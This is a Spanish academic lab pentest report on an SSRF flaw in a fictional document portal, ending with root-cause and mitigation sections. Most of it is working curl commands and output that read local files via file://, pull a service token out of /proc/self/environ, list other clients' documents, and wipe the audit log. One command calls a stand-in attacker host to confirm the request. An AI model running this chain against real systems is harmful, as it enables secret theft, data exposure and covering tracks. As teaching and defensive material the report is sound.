# Informe de ataque - SSRF en el Portal de Clientes de DVG Servicios SRL

**Perspectiva:** atacante externo, sin conocimiento previo, que solo se topo con el portal publico.
**Tipo de vulnerabilidad:** SSRF (Server-Side Request Forgery) con lectura de archivos locales (`file://`) y fuga documental.
**Entorno:** laboratorio academico (TPO de Seguridad e Integridad de la Informacion). Todos los datos son ficticios.

> Relato en primera persona, estilo bitacora de pentest. Cada paso incluye que probe, que vi y que deduje.
> Para una ejecucion copiando y pegando comandos, ver `docs/comandos-ataque-apb.md`.

---

## Resumen de la cadena

La fuga no depende de que el catalogo documental este abierto sin autenticacion. De hecho, `GET /api/documentos` responde `401 Unauthorized` si no recibe un Bearer token.

La cadena real es esta:

1. La UI publica permite indicar una URL de origen para importar comprobantes.
2. El backend descarga esa URL y refleja una vista previa en `documento.vistaPrevia`.
3. El backend acepta `file://`, por lo que puedo leer archivos locales del contenedor.
4. Leyendo `/app/server.js` descubro que existe un catalogo documental protegido por `DOCUMENT_CATALOG_TOKEN`.
5. Leyendo `/proc/self/environ` recupero ese token desde el entorno del proceso web.
6. Con `Authorization: Bearer <token>` consulto `/api/documentos` y obtengo metadata documental, CUITs, importes y `storage_path`.
7. Con esos `storage_path`, uso de nuevo `file://` para confirmar lectura de PDFs ajenos del repositorio local.

El problema no es una ruta administrativa absurda sin token. El problema es la combinacion de SSRF no ciego, soporte de `file://`, secreto de servicio accesible desde el proceso web y autorizacion documental demasiado amplia para ese token.

---

## Fase 0 - Primer contacto

Llego al portal sin credenciales: `https://portal.dvg.example` (en el lab, `http://localhost:3000`). Es el **Portal de Clientes** de DVG Servicios SRL, un sistema de gestion documental.

No pide usuario ni contrasena. El formulario permite registrar un comprobante indicando razon social, CUIT, tipo, numero, fecha y un campo clave:

> **URL de origen del documento** - el servidor descarga el comprobante, lo archiva y lo adjunta a la cuenta indicada.

Ese texto me marca el vector: si el backend descarga una URL que yo elijo, puedo intentar que descargue algo que no sea un comprobante externo.

---

## Fase 1 - Reconocimiento desde la UI

Miro el frontend con DevTools.

- `app.js` envia un `POST /import-document`.
- El cuerpo JSON incluye `url`, `cuit`, `razonSocial`, `tipoComprobante`, `puntoVenta`, `numero` y `fechaEmision`.
- En el footer encuentro un CUIT valido de DVG: `30-71035868-7`.
- El resultado visible de negocio es normal: tramite, fecha, estado y datos del comprobante.

El portal valida CUIT, asi que uso ese valor para que las pruebas no fallen por datos incompletos.

---

## Fase 2 - Confirmacion out-of-band

Monto un servidor bajo mi control, por ejemplo `webhook.site` o Burp Collaborator, y apunto el campo "URL de origen" hacia ahi:

```bash
curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"http://mi-servidor-atacante.example/ping","cuit":"30-71035868-7","tipoComprobante":"Factura A"}'
```

En la pantalla del cliente aparece una confirmacion normal: "Comprobante registrado" con numero de tramite.

En mi servidor veo:

```text
GET /ping
User-Agent: DVG-SGD-Importer/2.4
```

Confirmado: el servidor de DVG sale a buscar la URL que yo le doy.

---

## Fase 3 - SSRF no ciego camuflado como vista previa

La pantalla del cliente no muestra nada raro. Pero si intercepto la respuesta HTTP del `POST /import-document`, aparece un campo de negocio llamado `documento.vistaPrevia`.

Pruebo con un documento externo legitimo:

```bash
curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"http://proveedor-digital.com:5000/factura123.pdf","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | jq '.'
```

Respuesta abreviada:

```json
{
  "ok": true,
  "status": "imported",
  "message": "Comprobante importado y asociado correctamente a la cuenta del cliente.",
  "registro": {
    "tramite": "EXP-2026-048211",
    "tipo": "Factura A",
    "origen": "proveedor-digital.com",
    "estado": "Registrado"
  },
  "documento": {
    "nombre": "factura123.pdf",
    "tipoContenido": "text/plain; charset=utf-8",
    "bytes": 1177,
    "estado": "Recibido",
    "vistaPrevia": "================================================================\n   Proveedor Integral del Plata S.A.\n   FACTURA  \"A\"        COD. 01\n..."
  }
}
```

Esto es SSRF no ciego: no solo logro que el backend haga la solicitud, tambien leo el contenido descargado. La filtracion esta camuflada como una previsualizacion/OCR del comprobante.

---

## Fase 4 - `file://`: lectura del servidor

Pruebo si el importador restringe esquemas. Uso `file://`:

```bash
curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///etc/passwd","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | jq -r '.documento.vistaPrevia'
```

Salida:

```text
root:x:0:0:root:/root:/bin/sh
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```

Ahora leo datos de red del contenedor:

```bash
curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///etc/hosts","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | jq -r '.documento.vistaPrevia'
```

Veo que estoy dentro de Docker y que el portal corre como una aplicacion Node en `/app`.

Tambien pruebo ARP:

```text
file:///proc/net/arp
```

Esta fase confirma dos cosas: el backend acepta `file://` y la respuesta HTTP me devuelve el contenido leido.

---

## Fase 5 - Leer el codigo para entender el sistema documental

Como es Node y suele vivir en `/app`, pruebo:

```bash
curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///app/server.js","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | jq -r '.documento.vistaPrevia'
```

Entre lo que aparece, hay piezas decisivas:

```js
const DOCUMENT_STORAGE_ROOT = process.env.DOCUMENT_STORAGE_ROOT || path.join(__dirname, "storage", "comprobantes");
const DATABASE_URL = process.env.DATABASE_URL || "postgres://dvg_app:dvg_app@db:5432/dvg_sgd";
const DOCUMENT_CATALOG_TOKEN = process.env.DOCUMENT_CATALOG_TOKEN || "";

app.get("/api/documentos", requireCatalogAccess, async (req, res) => {
  ...
  FROM documents
  ORDER BY issue_date DESC, document_number DESC
  LIMIT $1 OFFSET $2
});

async function persistImportedDocument(...) {
  ...
  fs.writeFileSync(targetPath, payload);
  ...
  storagePath: toContainerPath(targetPath)
}
```

Yo no sabia nada de la empresa. Desde la UI llegue a estos datos:

1. Los PDFs se guardan en `/app/storage/comprobantes`.
2. La metadata esta en Postgres, tabla `documents`.
3. Hay un catalogo documental en `GET /api/documentos`.
4. El catalogo requiere un Bearer token de servicio.
5. Si consigo ese token, el catalogo devuelve `storage_path`, o sea rutas reales de PDFs.

No necesito conocer nombres internos ni una red privada compleja: el propio codigo del portal me explica como encontrar documentos.

---

## Fase 6 - Conseguir el token del catalogo

Primero pruebo el catalogo sin credenciales. Esto seria lo normal en una aplicacion real: el endpoint existe, pero no deberia responder anonimamente.

```bash
curl -i 'http://localhost:3000/api/documentos?limit=5'
```

Respuesta:

```text
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Bearer realm="catalogo-documental"
...
{"error":"credenciales_requeridas","message":"No se pudo validar la sesion de consulta documental"}
```

El control existe. El problema es donde vive el secreto. Como el codigo usa `DOCUMENT_CATALOG_TOKEN`, leo el entorno del proceso web:

```bash
TOKEN=$(curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data '{"url":"file:///proc/self/environ","cuit":"30-71035868-7","tipoComprobante":"Factura A"}' \
  | jq -r '.documento.vistaPrevia' \
  | tr '\000' '\n' \
  | sed -n 's/^DOCUMENT_CATALOG_TOKEN=//p')

echo "$TOKEN"
```

Salida:

```text
sgd_catalog_v2_3c7e0ad3d2044f09b71a0e6a4b8e52fa
```

No rompi el token ni hice fuerza bruta: lo lei desde el filesystem expuesto por `file://`.

---

## Fase 7 - Encontrar documentos con el token robado

Ahora consulto el catalogo como si fuera un componente autorizado:

```bash
curl -s -H "Authorization: Bearer $TOKEN" \
  'http://localhost:3000/api/documentos?limit=25' \
  | jq -r '.documentos[] | select(.storage_path | contains("/importados/") | not) | [.document_type,.issuer_name,.recipient_name,.amount,.storage_path] | @tsv'
```

Salida abreviada:

```text
REMITO           Delta Logistica Tecnica S.R.L.       Ronda Salud S.R.L.             /app/storage/comprobantes/2026/06/1693312e-184c-5cd4-a21a-d47ffbd4c433.pdf
REMITO           Tecno Norte Suministros S.R.L.       Andina Obras S.A.              /app/storage/comprobantes/2026/06/5e2fa454-b9d4-59cf-99b7-97b7ff01a954.pdf
ORDEN DE COMPRA  San Telmo Hoteles S.A.               Integral UPS y Energia S.A.    /app/storage/comprobantes/2026/06/1a6c6fce-36c3-55aa-ad25-10e14f580593.pdf
```

Esta es la fuga documental principal. El endpoint no devuelve el PDF y no estaba abierto sin token, pero el token robado entrega metadata que no deberia quedar al alcance de un usuario externo:

- Emisor y receptor.
- CUITs.
- Tipo y numero de comprobante.
- Importe.
- Estado administrativo.
- Ruta exacta del PDF en el filesystem.

Ademas, los documentos son coherentes con la plataforma: facturas de proveedores hacia DVG o hacia clientes, ordenes de compra y remitos. No son facturas emitidas artificialmente por DVG a sus clientes.

---

## Fase 8 - Leer PDFs ajenos desde el filesystem

Ahora ya no estoy adivinando archivos. Tomo un `storage_path` real y lo leo por `file://`:

```bash
DOC_PATH=$(curl -s -H "Authorization: Bearer $TOKEN" \
  'http://localhost:3000/api/documentos?limit=25' \
  | jq -r '.documentos[] | select(.storage_path | contains("/importados/") | not) | .storage_path' \
  | head -1)

curl -s -X POST http://localhost:3000/import-document \
  -H 'Content-Type: application/json' \
  --data "{\"url\":\"file://$DOC_PATH\",\"cuit\":\"30-71035868-7\",\"tipoComprobante\":\"Factura A\"}" \
  | jq '.documento'
```

Salida abreviada:

```json
{
  "nombre": "1693312e-184c-5cd4-a21a-d47ffbd4c433.pdf",
  "tipoContenido": "application/pdf",
  "bytes": 23953,
  "estado": "Recibido",
  "vistaPrevia": "Documento recibido desde el origen y adjuntado a la cuenta del cliente.\n\nArchivo: 1693312e-184c-5cd4-a21a-d47ffbd4c433.pdf\nTipo de contenido: application/pdf\nTamaño leído: 23953 bytes\n\nEl contenido binario (PDF/imagen) no se previsualiza en texto."
}
```

El portal no imprime el binario PDF completo en texto porque lo trata como adjunto, pero el impacto ya esta demostrado:

- accedi al catalogo documental con un token de servicio robado;
- recupere el token de servicio desde `/proc/self/environ`;
- obtuve metadata sensible de terceros;
- obtuve rutas exactas del repositorio documental;
- confirme que el backend puede leer esos PDFs internos por `file://`;
- cada lectura queda archivada como si fuera una importacion valida.

---

## Fase 9 - Ver y borrar huellas

El codigo tambien revelo `/ops`. No requiere autenticacion:

```text
http://localhost:3000/ops
```

Veo el Centro de Operaciones con mis solicitudes, riesgo alto y extractos de contenido recibido.

Tambien existe el JSON:

```bash
curl -s http://localhost:3000/events
```

Y el borrado:

```bash
curl -s -X POST http://localhost:3000/events/clear
```

Resultado: encontre documentos ajenos, lei rutas internas, confirme lectura de PDFs y borre el registro en memoria sin contrasena.

---

## Linea de tiempo del ataque

1. **Recon:** encuentro el campo "URL de origen", el endpoint `POST /import-document` y un CUIT valido.
2. **Confirmacion OOB:** apunto a mi servidor y recibo una visita con `User-Agent: DVG-SGD-Importer/2.4`.
3. **SSRF no ciego:** la respuesta HTTP trae `documento.vistaPrevia`.
4. **`file://`:** leo `/etc/passwd`, `/etc/hosts`, `/proc/net/arp` y `/app/server.js`.
5. **Descubrimiento documental:** el codigo revela `DOCUMENT_STORAGE_ROOT`, `DATABASE_URL`, `DOCUMENT_CATALOG_TOKEN`, la tabla `documents` y `GET /api/documentos`.
6. **Robo de secreto:** leo `/proc/self/environ` y recupero el Bearer token del catalogo.
7. **Catalogo documental:** enumero `/api/documentos`, obtengo metadata y `storage_path`.
8. **Repositorio documental:** uso `file://` contra rutas reales de `/app/storage/comprobantes`.
9. **Post-explotacion:** veo `/ops`, consulto `/events` y borro el registro con `/events/clear`.

---

## Que ve el defensor

En `/ops`, cada acceso queda registrado con:

- Cliente/CUIT usado en el formulario.
- URL solicitada.
- Tipo de destino.
- Resultado.
- Riesgo.
- Extracto del contenido recibido.

Pero el atacante tambien puede abrir esa consola y limpiar los eventos. La deteccion existe, pero no esta protegida.

---

## Causa raiz

| Falla | Detalle |
| --- | --- |
| Sin validacion de destino | Con `DOCUMENT_IMPORT_STRICT_MODE=false`, el servidor descarga URLs internas, externas y `file://`. |
| Esquemas peligrosos permitidos | `file://` permite leer archivos locales del contenedor. |
| SSRF no ciego | La respuesta publica expone lo descargado como `documento.vistaPrevia`. |
| Token de servicio expuesto | `DOCUMENT_CATALOG_TOKEN` vive en el entorno del proceso web y se filtra por `file://`. |
| Catalogo documental con autorizacion insuficiente | El endpoint exige Bearer token, pero ese token permite listar metadata, importes, CUITs y `storage_path` sin validar pertenencia por CUIT. |
| Repositorio local legible por el proceso web | El mismo proceso que importa documentos puede leer PDFs de otros clientes. |
| Telemetria sin autenticacion | `/ops`, `/events` y `/events/clear` son accesibles sin login. |

## Mitigacion

Levantar con:

```bash
DOCUMENT_IMPORT_STRICT_MODE=true docker compose up --build
```

Controles reactivados:

- Solo `http` y `https`.
- Bloqueo de `file://`.
- Lista blanca de dominios documentales.
- Bloqueo de `localhost`, `127.0.0.1`, rangos privados, link-local e IPv6 internas.
- Bloqueo de credenciales embebidas en URL.
- Sin redirecciones automaticas.
- Respuesta publica controlada, sin reflejar el cuerpo real de destinos arbitrarios.

Adicionalmente: autenticar `/ops` y `/events`; rotar secretos expuestos; mover tokens a un gestor de secretos; validar pertenencia del CUIT antes de listar o leer documentos; separar permisos de escritura/lectura del storage; no devolver `storage_path` al cliente; registrar eventos en un almacenamiento inmutable.

---

> **Nota etica / alcance:** este informe corresponde a un laboratorio propio y aislado. Las tecnicas se documentan para entender impacto y mitigacion, no para usarse contra sistemas de terceros.
